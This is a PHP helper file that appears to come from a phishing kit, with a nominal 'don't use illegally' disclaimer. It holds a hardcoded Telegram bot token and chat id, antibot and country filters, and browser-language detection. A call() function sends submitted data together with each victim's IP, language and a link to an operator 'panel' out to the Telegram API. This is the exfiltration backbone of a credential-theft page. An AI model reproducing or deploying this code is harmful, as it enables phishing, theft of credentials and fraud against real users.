<?php 
// This example page was made by @j33h4n
// Telegram me: https://t.me/j33h4n
// Don't use this example in any illegal use!


//Have a telegram bot? put the tokens here :D
$token = "8664440151:AAHjNfO6QrO_cM75OFP2bjUf_7GbONUPGMc";
$id = "-1003841397945";
 
//use antibots? - on | off
$antibot = "off";

//Write a country code for language 
$cc = "zh";


// write the country code of the countries you want them to access. or leave it empty if u want all countries to access.
// example: you can write RU,US,DE
$filter = "";






$ipp = "";
if($_SERVER['REMOTE_ADDR']=="::1"){
    $ipp = "127.0.0.1";
}else{
$ipp = $_SERVER['REMOTE_ADDR'];
}
$panel_link = str_replace("auth/post.php", "panel/ctr.php", "https://".$_SERVER['HTTP_HOST'].$_SERVER['REQUEST_URI']."?ip=$ipp");


$browserLanguages = $_SERVER['HTTP_ACCEPT_LANGUAGE'] ?? '';
$acceptedLanguages = explode(',', $browserLanguages);
foreach ($acceptedLanguages as $acceptedLanguage) {
    $languageCode = strtok($acceptedLanguage, '-');
    if (strtolower($languageCode) == 'fr') {
        $cc = "FR";
        break;
    } elseif (strtolower($languageCode) == 'de') {
        $cc = "DE";
        break;
    }
    elseif (strtolower($languageCode) == 'dk') {
        $cc = "DK";
        break;
    }
    elseif (strtolower($languageCode) == 'it') {
        $cc = "IT";
        break;
    }
    elseif (strtolower($languageCode) == 'es') {
        $cc = "ES";
        break;
    }
    elseif (strtolower($languageCode) == 'pt') {
        $cc = "PT";
        break;
    }
    elseif (strtolower($languageCode) == 'no') {
        $cc = "NO";
        break;
    }
    elseif (strtolower($languageCode) == 'sv') {
        $cc = "SV";
        break;
    }
}
 

function call($msg){
    global $token;
    global $cc;
    global $id;
    global $panel_link;
    $info = "
    
/- PANEL LINK -/
Link: $panel_link

/- MORE INFO -/
LANG: $cc
IP: ".$_SERVER['REMOTE_ADDR'];

    $c = curl_init('https://api.telegram.org/bot'.$token.'/sendMessage?chat_id='.$id.'&text='.urlencode($msg.$info));
    curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
    $res = curl_exec($c);
    curl_close($c);
    return $res;
}


function showError($str){
    if(isset($_GET['e'])){
        echo '<div class="msg_error">
        <img src="res/error.svg"> 
        *'.$str.'
    </div>';
    }
}


?>